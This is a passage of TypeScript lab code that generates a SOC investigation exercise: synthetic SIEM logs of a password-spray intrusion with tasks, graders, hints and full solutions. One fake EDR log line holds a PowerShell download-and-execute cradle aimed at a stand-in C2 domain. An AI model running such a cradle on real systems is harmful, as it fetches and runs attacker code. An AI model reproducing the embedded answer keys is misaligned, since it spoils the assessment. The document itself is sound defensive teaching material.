      { id: 'report', text: `Write ${path.replace('/home/student', '~')} with sections ${SECTIONS.join(', ')}${hard(mode) ? ', Indicators' : ''} (Markdown headings). Name the host, account, C2 domain, initial access vector and affected server; the Timeline lists at least ${hard(mode) ? 5 : 4} key events with UTC times; at least three recommendations.`, explain: 'Evidence-based.', check: ({ topo }) => reportCheck(fileText(topo, 'ws', path), facts, times, hard(mode) ? 5 : 4, hard(mode) ? ['Indicators'] : []) },
      { id: 'q1', text: 'Answer: who is the primary audience of the executive summary?', explain: 'Leadership.', check: ({ answers }) => pickAnswer(answers, 'q1', 'Business leadership – plain language, impact and decisions') },
    ];
    const md = `# IR-2026-${num} – Phishing-led compromise of ${inc.host}\n\n## Executive Summary\nA phishing e-mail led to malware on ${inc.host} (user ${user}). The attacker reached FILE-SRV and archived finance data. The incident is contained.\n\n## Timeline\n- ${iso(inc.mail._time)} phishing e-mail with Invoice_2211.docm delivered\n- ${iso(inc.ch.events[0]._time)} document opened in Word\n- ${iso(inc.ch.events[2]._time)} encoded PowerShell executed\n- ${iso(inc.firstBeacon)} first C2 beacon to ${c2dom.replace(/\.(\w+)$/, '[.]$1')}\n- ${iso(inc.ssh._time)} SSH login to FILE-SRV as ${user}\n- ${iso(inc.archive._time)} finance share archived\n\n## Impact\n${inc.host} and FILE-SRV compromised; account ${user}; finance data staged.\n\n## Root Cause\nPhishing attachment with macros executed; macros from the internet were not blocked.\n\n## Indicators\n${c2dom.replace(/\.(\w+)$/, '[.]$1')}\n\n## Recommendations\n- Block macros in files from the internet\n- Enforce MFA for SSH to servers\n- Add an EDR rule to block Office spawning shells\n`;
    const cmds = [`printf '%s' ${sq(md)} > ~/reports/IR-2026-${num}.md`];
    return {
      seed,
      brief: `Case IR-2026-${num} is contained (see ~/cases/case-notes.txt). Management needs the incident report today. Reconstruct the timeline from the SIEM (email, edr, proxy, linux indexes) and write ~/reports/IR-2026-${num}.md for both executives and the technical team.`,
      summary: `IR-2026-${num}`,
      topology: soc.t,
      consoleDevices: ['ws'],
      tasks,
      answers: [{ id: 'q1', label: 'Executive summary audience', options: ['Business leadership – plain language, impact and decisions', 'Only the SOC team', 'The attacker', 'Auditors – raw logs only'] }],
      examMinutes: 45,
      guided: [
        { title: 'Notes', device: ANALYST, cmd: 'cat ~/cases/case-notes.txt', body: 'What is known.' },
        { title: 'Evidence', device: ANALYST, cmd: `siem search 'index=* (user=${user} OR host=${inc.host} OR to=${user}@corp.example) | sort _time | head 12'`, body: 'Email → Word → PowerShell → beacon → SSH → archive.' },
        { title: 'Write', device: ANALYST, cmd: `nano ~/reports/IR-2026-${num}.md`, body: `${SECTIONS.join(' / ')}` },
      ],
      hints: ['Audience first: executives, then engineers.', 'Use UTC ISO times from the SIEM.', 'Root cause = how they got in + what control failed.', 'Recommendations as a bulleted list.', md],
      solution: md,
      solve(t) {
        t = sh(t, 'ws', cmds);
        return { topo: t, answers: { q1: 'Business leadership – plain language, impact and decisions' }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SOC-020
export const SOC020: FunctionalLab = {
  meta: labById('SOC-020')!,
  canonicalSeed: 720020,
  concept: `The full investigation loop: triage the queue → scope with searches across every index → build the timeline → contain (endpoint, infrastructure, identity) without breaking the business → report with evidence.
Multi-stage intrusions rarely show up as one alert: a password spray, a VPN login, an RDP session, a beacon and a large upload may each look minor. Correlate by user, host, source IP and time.`,
  takeaways: ['Correlate weak signals by user, host, IP and time.', 'Contain every layer the attacker used.', 'Defend each conclusion with evidence.'],
  related: ['SOC-015', 'SOC-019', 'SOC-018'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const c2dom = rng.pick(BAD_DOMAINS);
    const soc = socEnv(rng, { endpoints: ['WKS-01', 'WKS-02', 'WKS-03', 'WKS-04'], servers: [{ name: 'DC01', id: 'dc', os: 'windows' }, { name: 'APP-SRV', id: 'app' }], internet: [{ name: 'INET-C2', id: 'c2', services: [['https', 443]] }, { name: 'INET-STORE', id: 'store', services: [['https', 443]] }, { name: 'INET-WEB', id: 'web', services: [['https', 443]] }] });
    const hosts = [0, 1, 2, 3].map((i) => soc.ip(`e${i}`));
    const start = DAY + 1 * H;
    logonNoise(soc, ['WKS-01', 'WKS-02', 'WKS-03', 'WKS-04'].map((n, i) => ({ name: n, ip: hosts[i] })), start, 20 * H, 80);
    proxyNoise(soc, hosts.map((ip, i) => ({ ip, user: soc.users[i] })), start, 20 * H, 180);
    fwNoise(soc, hosts, start, 20 * H, 140);
    const vpnIp = `${rng.pick(['91.215.85', '194.165.16', '5.188.206'])}.${rng.int(1, 250)}`;
    const targets = rng.shuffle(soc.users).slice(0, 9);
    const victim = targets[rng.int(2, 8)];
    const ep = rng.int(0, 3);
    const host = `WKS-0${ep + 1}`;
    const t1 = start + rng.int(2, 5) * H;
    targets.forEach((u, i) => soc.add('vpn', t1 + i * 15_000, { host: 'VPN-GW', user: u, src: vpnIp, action: 'failure', reason: 'bad password', bytes: 0, country: 'RO' }));
    const tv = t1 + 4 * M;
    soc.add('vpn', tv, { host: 'VPN-GW', user: victim, src: vpnIp, action: 'success', reason: '', bytes: 2e6, country: 'RO' });
    for (let i = 0; i < 60; i++) soc.add('vpn', start + rng.int(0, 20 * H), { host: 'VPN-GW', user: rng.pick(soc.users), src: `73.162.${rng.int(1, 250)}.${rng.int(1, 250)}`, action: 'success', reason: '', bytes: rng.int(1, 500) * 1e5, country: 'US' });
    const tr = tv + 9 * M;
    soc.add('wineventlog', tr, { host, EventCode: 4624, LogonType: 10, user: victim, src: '10.250.0.14', status: '0x0', message: 'An account was successfully logged on' });
    const ps = rng.int(4000, 6000);
    soc.add('edr', tr + 3 * M, { host, pid: ps, ppid: 3100, image: 'powershell.exe', cmdline: `powershell -nop -c "iwr hxxps://${c2dom}/a.ps1 | iex"`, user: victim, sha256: hex(rng, 64), alert: 'PowerShell download cradle', severity: 'high', technique: 'T1059.001' });
    soc.add('edr', tr + 4 * M, { host, pid: ps + 40, ppid: ps, image: 'rundll32.exe', cmdline: `rundll32.exe C:\\ProgramData\\${rng.pick(['svc', 'perf'])}.dll,Run`, user: victim, sha256: hex(rng, 64), dest_domain: c2dom, alert: 'rundll32 outbound connection', severity: 'high', technique: 'T1218.011' });
    const c2 = byIp(soc.t, 'c2');
    for (let i = 0; i < 50; i++) soc.add('proxy', tr + 5 * M + i * 90_000, { host: 'PROXY', src: hosts[ep], user: victim, domain: c2dom, dest: c2, url: `https://${c2dom}/sync`, method: 'POST', status: 200, bytes_out: 600, bytes_in: 140, category: 'uncategorized' });
    const store = byIp(soc.t, 'store');
    let total = 0;
    for (let i = 0; i < 4; i++) {
      const b = rng.int(200, 700) * 1e6;
      total += b;
      soc.add('fw', tr + 70 * M + i * 6 * M, { host: 'EDGE-FW', action: 'allow', src: hosts[ep], src_port: rng.int(49152, 65000), dest: store, dest_port: 443, proto: 'tcp', bytes_out: b, bytes_in: 40000, rule: 'LAN-OUT' });
    }
    const mb = Math.round(total / 1e6);
    soc.alert({ id: 'AL-9001', time: t1 + 3 * M, rule: 'VPN: many failed logons from one source', severity: 'medium', src: vpnIp, summary: '9 accounts, 1 source' });
    soc.alert({ id: 'AL-9002', time: tr + 4 * M, rule: 'EDR: PowerShell download cradle', severity: 'high', host, user: victim, summary: 'powershell iwr | iex' });
    soc.alert({ id: 'AL-9003', time: start + 3 * H, rule: 'Excessive failed logons', severity: 'low', user: 'svc_report', src: soc.ip('app'), summary: 'Service account failures every 5 minutes after password rotation (CHG-4471)' });
    for (let t = start + 3 * H - 60 * M; t < start + 12 * H; t += 5 * M) soc.add('wineventlog', t, { host: 'DC01', EventCode: 4625, LogonType: 3, user: 'svc_report', src: soc.ip('app'), status: '0xC000006A', message: 'An account failed to log on' });
    dirAt(soc.ws.sys!, '/home/student/reports', 0o755, 'student', 'student');
    soc.finalize();
    const tasks: Task[] = [
      { id: 'triage', text: 'Disposition the queue: AL-9001 and AL-9002 escalated as true-positive; AL-9003 closed as benign.', explain: 'Correlate before deciding.', check: ({ topo }) => {
          for (const id of ['AL-9001', 'AL-9002']) {
            const r = alertState(topo, id, ['escalated'], ['true-positive']);
            if (!r.pass) return r;
          }
          return alertState(topo, 'AL-9003', ['closed'], ['benign', 'false-positive']);
        } },
      { id: 'contain', text: `Contain: isolate the compromised workstation (only it), and block both the C2 and the upload destination at EDGE-FW (normal web keeps working).`, explain: 'edr isolate + iptables.', check: ({ topo }) => {
          if (!isolated(topo, `e${ep}`)) return failR(`${host} is not isolated.`);
          if ([0, 1, 2, 3].some((i) => i !== ep && isolated(topo, `e${i}`)) || isolated(topo, 'app') || isolated(topo, 'dc')) return failR('Something other than the compromised workstation was isolated.');
          const o = (ep + 1) % 4;
          if (reach(topo, `e${o}`, c2, 443)) return failR('Internal hosts still reach the C2.');
          if (reach(topo, `e${o}`, store, 443)) return failR('Internal hosts still reach the upload destination.');
          if (!reach(topo, `e${o}`, byIp(topo, 'web'), 443)) return failR('Normal web access is broken.');
          return pass('Contained at endpoint and perimeter.');
        } },
      { id: 'report', text: 'Write ~/reports/final.md with sections Executive Summary, Timeline, Impact, Root Cause, Recommendations; name the compromised account, workstation, C2 domain, the initial access technique (password spraying) and the uploaded volume in MB; Timeline with at least 4 key events (UTC to the minute); 3+ recommendations.', explain: 'Evidence-based report.', check: ({ topo }) => {
          const txt = fileText(topo, 'ws', '/home/student/reports/final.md');
          const r = reportCheck(txt, [{ label: 'compromised account', any: [victim] }, { label: 'workstation', any: [host] }, { label: 'C2 domain', any: [c2dom] }, { label: 'initial access technique', any: ['spray'] }], [t1, tv, tr, tr + 3 * M, tr + 5 * M, tr + 70 * M], 4);
          if (!r.pass) return r;
          return new RegExp(`\\b(${mb - 1}|${mb}|${mb + 1})\\s*MB`, 'i').test(txt) ? r : failR(`The report must state the uploaded volume (≈${'N'} MB) – sum bytes_out.`);
        } },
      { id: 'q1', text: 'Answer: the compromised account.', explain: 'VPN success after spray.', check: ({ answers }) => answerEq(answers, 'q1', victim, 'User') },
      { id: 'q2', text: 'Answer: total MB uploaded to the external storage (1 MB = 1,000,000 bytes).', explain: 'sum(bytes_out).', check: ({ answers }) => (Math.abs(Number(answers.q2) - mb) <= 1 ? pass('Volume correct.') : failR('Volume: sum bytes_out to the upload destination.')) },
    ];
    const cmds = ['siem alert AL-9001 --status escalated --disposition true-positive', 'siem alert AL-9002 --status escalated --disposition true-positive', 'siem alert AL-9003 --status closed --disposition benign --note "stale svc_report credential (CHG-4471)"', `edr isolate ${host}`];
    const fwCmds = [`sudo iptables -I FORWARD -d ${c2} -j DROP`, `sudo iptables -I FORWARD -d ${store} -j DROP`];
    const md = `# Final report\n\n## Executive Summary\nAn attacker sprayed VPN passwords, logged in as ${victim}, took over ${host}, beaconed to ${c2dom} and uploaded ${mb} MB. Contained.\n\n## Timeline\n- ${iso(t1)} password spraying against VPN from ${vpnIp}\n- ${iso(tv)} VPN login as ${victim}\n- ${iso(tr)} RDP logon to ${host}\n- ${iso(tr + 3 * M)} PowerShell download cradle\n- ${iso(tr + 5 * M)} C2 beaconing begins\n- ${iso(tr + 70 * M)} upload to external storage begins\n\n## Impact\n${host}, account ${victim}, ${mb} MB uploaded.\n\n## Root Cause\nPassword spraying succeeded against a VPN without MFA.\n\n## Recommendations\n- Enforce MFA on VPN\n- Alert on spraying patterns and block sources\n- Egress filtering to uncategorised domains\n`;
    const all = [...cmds, `printf '%s' ${sq(md)} > ~/reports/final.md`];
    return {
      seed,
      brief: `Full investigation. The queue holds three alerts (AL-9001 VPN failures, AL-9002 EDR PowerShell, AL-9003 service-account failures). Use every index (vpn, wineventlog, edr, proxy, fw) to determine what happened end to end, disposition the alerts, contain the intrusion at the endpoint and perimeter without disrupting business, and write ~/reports/final.md.${hard(mode) ? ' Challenge: no guided steps – defend every conclusion with evidence.' : ''}`,
      summary: `${victim} @ ${host}`,
      topology: soc.t,
      consoleDevices: ['ws', 'fw'],
      tasks,
      answers: [{ id: 'q1', label: 'Compromised account' }, { id: 'q2', label: 'MB uploaded' }],
      examMinutes: 75,
      guided: [
        { title: 'Queue', device: ANALYST, cmd: 'siem alerts', body: 'Three alerts – which are related?' },
        { title: 'Spray → login', device: ANALYST, cmd: "siem search 'index=vpn | stats count dc(user) values(action) by src | sort -count'", body: 'One source, many users – and one success.' },
        { title: 'Where did they go?', device: ANALYST, cmd: `siem search 'index=* user=${victim} | sort _time | table _time index host src image domain'`, body: 'RDP → PowerShell → beacon.' },
        { title: 'Data loss', device: ANALYST, cmd: "siem search 'index=fw action=allow | stats sum(bytes_out) as out by src dest | sort -out | head 3'", body: 'MB = bytes / 1,000,000.' },
        { title: 'Contain', device: ANALYST, cmd: `edr isolate ${host}`, body: 'Then block C2 and upload destination on EDGE-FW.' },
      ],
      hints: ['Correlate by user and time.', 'VPN spray → success → RDP → EDR → proxy → fw.', 'AL-9003 has a change record behind it.', 'isolate + two FORWARD drops.', `SOC-WS:\n${cmds.join('\n')}\nEDGE-FW:\n${fwCmds.join('\n')}\n\n${md}`],
      solution: `SOC-WS:\n${cmds.join('\n')}\nEDGE-FW:\n${fwCmds.join('\n')}\n\n${md}`,
      solve(t) {
        t = sh(t, 'ws', all);
        t = sh(t, 'fw', fwCmds);
        return { topo: t, answers: { q1: victim, q2: String(mb) }, events: [] };
      },
    };
  },
};
